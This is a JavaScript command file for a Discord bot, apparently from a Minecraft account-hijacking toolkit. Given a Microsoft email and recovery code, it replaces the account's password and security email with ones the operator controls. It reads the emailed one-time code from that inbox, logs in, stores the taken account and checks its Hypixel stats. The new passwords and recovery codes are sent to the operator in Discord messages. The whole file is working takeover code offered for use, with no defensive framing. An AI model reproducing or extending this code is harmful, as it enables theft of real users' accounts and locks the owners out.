const { ButtonBuilder, ButtonStyle, ActionRowBuilder } = require('discord.js');
const recoveryCodeSecure = require('../../utils/secure/recoveryCodeSecure.js');
const { domains } = require("../../../config.json");
const generate = require('../../utils/generate');
const { getEmailDescription } = require('../../utils/utils/getEmailDescription.js');
const { extractCode } = require("../../utils/utils/extractCode.js");
const listAccount = require("../../utils/accounts/listAccount.js");
const login = require('../../utils/secure/login.js');
const { queryParams } = require("../../../db/database.js");
const secure = require('../../utils/secure/recodesecure.js');
const generateuid = require('../../utils/generateuid');
const getCredentials = require('../../utils/info/getCredentials.js');
const insertaccount = require("../../../db/insertaccount");
const getStats = require('../../utils/hypixelapi/getStats.js');
const statsembed = require("../../utils/stats/statsembed.js");
const mcregex = require("../../utils/utils/mcregex.js");
const otp = require('../../utils/utils/otp.js');
const { failedembed } = require('../../utils/embeds/embedhandler.js');
const sendotp = require("../../utils/secure/sendotp.js")

// helper to always return "Couldn't full-secure"
async function couldntFullSecure(interaction, data, reason) {
    let recsecId = generate(32);
    await queryParams(
        `INSERT INTO actions(id, action) VALUES(?, ?)`,
        [`${recsecId}`, `copyrec|${data.email2}|${data.secEmail}|${data.password}|${data.recoveryCode}`]
    );

    const msg = {
        embeds: [
            {
                title: `Couldn't full-secure: ${reason}`,
                fields: [
                    { name: "Email", value: "```\n" + data.email2 + "\n```", inline: true },
                    { name: "Security Email", value: "```\n" + data.secEmail + "\n```", inline: true },
                    { name: "Password", value: "```\n" + data.password + "\n```", inline: false },
                    { name: "Recovery Code", value: "```\n" + data.recoveryCode + "\n```", inline: false }
                ],
                color: 0xF06BCB
            }
        ],
        components: [
            new ActionRowBuilder().addComponents(
                new ButtonBuilder()
                    .setCustomId(`copyrec|${recsecId}`)
                    .setLabel('Copy Text')
                    .setStyle(ButtonStyle.Secondary)
            )
        ],
        ephemeral: true
    };

    await interaction.user.send(msg);
    return interaction.editReply(msg);
}

module.exports = {
    name: "recsecure",
    userOnly: true,
    callback: async (client, interaction) => {
        const processStartTime = Date.now();
        const email = interaction.components[0].components[0].value;
        const recoveryCode = interaction.components[1].components[0].value;
        const mcign = interaction.components[2].components[0].value || null;

        if (!email || !/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email)) {
            return interaction.reply({
                content: "Please enter a valid email address!",
                ephemeral: true
            });
        }
        if (!recoveryCode || !/^[A-Za-z0-9]{5}-[A-Za-z0-9]{5}-[A-Za-z0-9]{5}-[A-Za-z0-9]{5}-[A-Za-z0-9]{5}$/.test(recoveryCode)) {
            return interaction.reply({
                content: "Please enter a valid 25-character recovery code (format: XXXXX-XXXXX-XXXXX-XXXXX-XXXXX)!",
                ephemeral: true
            });
        }
        if (mcign && !mcregex(mcign)) {
            return interaction.reply({
                content: "Please enter a valid Minecraft username!",
                ephemeral: true
            });
        }

        let settings = await queryParams(`SELECT * FROM secureconfig WHERE user_id=?`, [interaction.user.id]);
        if (settings.length === 0) {
            return interaction.reply({
                content: `Couldn't get your settings!`,
                ephemeral: true
            });
        }
        settings = settings[0];
        console.log('Settings:', settings);

        await interaction.deferReply({ ephemeral: true });

        const chosenDomain = (settings?.domain && settings.domain.trim()) || (Array.isArray(domains) && domains.find(d => d && d.trim())) || "";
        if (!chosenDomain) {
            return interaction.editReply({
                content: "No email domain is configured! Set one in `/config` or `config.json`.",
                ephemeral: true
            });
        }
        const secEmail = `${generate(16)}@${chosenDomain}`;
        const password = generate(16);
        if (!/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(secEmail) || secEmail.length > 254) {
            return interaction.editReply({
                content: "Generated security email is invalid!",
                ephemeral: true
            });
        }
        if (password.length < 8) {
            return interaction.editReply({
                content: "Generated password is too short!",
                ephemeral: true
            });
        }

        const data = await recoveryCodeSecure(email, recoveryCode, secEmail, password);
        console.log('recoveryCodeSecure response:', JSON.stringify(data, null, 2));

        if (data === null) {
            return interaction.editReply({ content: `Invalid email address`, ephemeral: true });
        }
        if (data === 'tfa') {
            return interaction.editReply({ content: `Cannot secure when 2FA is enabled.`, ephemeral: true });
        }
        if (data === 'invalid') {
            return interaction.editReply({ content: `Invalid Recovery Code!`, ephemeral: true });
        }
        if (data === 'same') {
            return interaction.editReply({
                content: `You entered the same password or security email for securing or Microsoft is giving invalid responses!`,
                ephemeral: true
            });
        }
        if (data?.error) {
            return interaction.editReply({
                content: `An unexpected error occurred: ${data.error}`,
                ephemeral: true
            });
        }
        if (!data?.email2 || !data?.recoveryCode || !data?.secEmail || !data?.password) {
            console.error('Invalid data structure from recoveryCodeSecure:', JSON.stringify(data, null, 2));
            return interaction.editReply({
                content: `An unexpected error occurred: Invalid data structure from securing process`,
                ephemeral: true
            });
        }

        const time = Date.now();
        let profiles = await getCredentials(data.email2, true);

        if (!profiles?.Credentials?.OtcLoginEligibleProofs || profiles.Credentials.OtcLoginEligibleProofs.length === 0) {
            return couldntFullSecure(interaction, data, "Failed to find sec emails.");
        }

        let secEmail1 = profiles.Credentials.OtcLoginEligibleProofs[0];
        const targetLoginEmail = data.email2 || email;
        const otpSent = await sendotp(targetLoginEmail, secEmail1.data);

        // --- Wait for OTP loop ---
        const waitForOtp = async (startTime, secEmail, timeoutMs = 120000, intervalMs = 3000) => {
            const deadline = Date.now() + timeoutMs;
            while (Date.now() < deadline) {
                try {
                    const code = await getEmailDescription(startTime, secEmail, true);
                    if (code) return code;
                } catch (err) {
                    console.error("Error while fetching OTP:", err);
                }
                await new Promise(r => setTimeout(r, intervalMs));
            }
            return null;
        };

        let code = null;
        if (otpSent) {
            code = await waitForOtp(time, data.secEmail);
        }

        let host = null;
        if (otpSent && code) {
            host = await login({ email: targetLoginEmail, id: secEmail1.data, code: code }, null);
            if (!host) {
                return couldntFullSecure(interaction, data, "OTP Disabled before login!");
            }
        } else {
            // Fallback to password + security email proof login if OTP email wasn't captured
            host = await login({
                email: targetLoginEmail,
                password: data.password,
                secId: secEmail1 ? secEmail1.data : null,
                secEmail: data.secEmail
            }, null);
        }

        if (host) {
            // continue securing...
            const processEndTime = Date.now();
            const rectaken = (processEndTime - processStartTime) / 1000;
            const uid = await generateuid();

            const embed = {
                title: `This account is being automatically secured, you will be dmed when finished`,
                color: 0xF06BCB
            };

            const components = [
                new ActionRowBuilder().addComponents(
                    new ButtonBuilder()
                        .setCustomId(`status|${uid}`)
                        .setLabel('? Status')
                        .setStyle(ButtonStyle.Primary)
                )
            ];

            const statusMsg = {
                embeds: [embed],
                components: components,
                ephemeral: true
            };

            await interaction.editReply(statusMsg);
            await interaction.user.send(statusMsg);

            const acc = await secure(host, settings, uid, mcign);
            await insertaccount(acc, uid, interaction.user.id, settings.secureifnomc);

            const failedmsg = await failedembed(acc, uid);
            if (failedmsg.failed) {
                await interaction.followUp(failedmsg.failedmsg);
                await interaction.user.send(failedmsg.failedmsg);
                return;
            }

            let timetaken = parseFloat(acc.timeTaken) + rectaken;
            acc.timeTaken = Math.round(timetaken);

            const msg = await listAccount(acc, uid, client, interaction);
            const statsEmb = await statsembed(client, acc, interaction);

            await interaction.followUp({
                ...msg,
                ephemeral: true
            });
            await interaction.user.send(statsEmb);
            await interaction.user.send(msg);

            return;
        } else {
            // fallback if OTP failed
            let reason;
            if (!otpSent) {
                reason = "Couldn't send OTP code!";
            } else if (!code) {
                reason = "Microsoft sent no code email or it wasn't captured in time!";
            } else {
                reason = "Couldn't extract code from email!";
            }
            return couldntFullSecure(interaction, data, reason);
        }
    }
};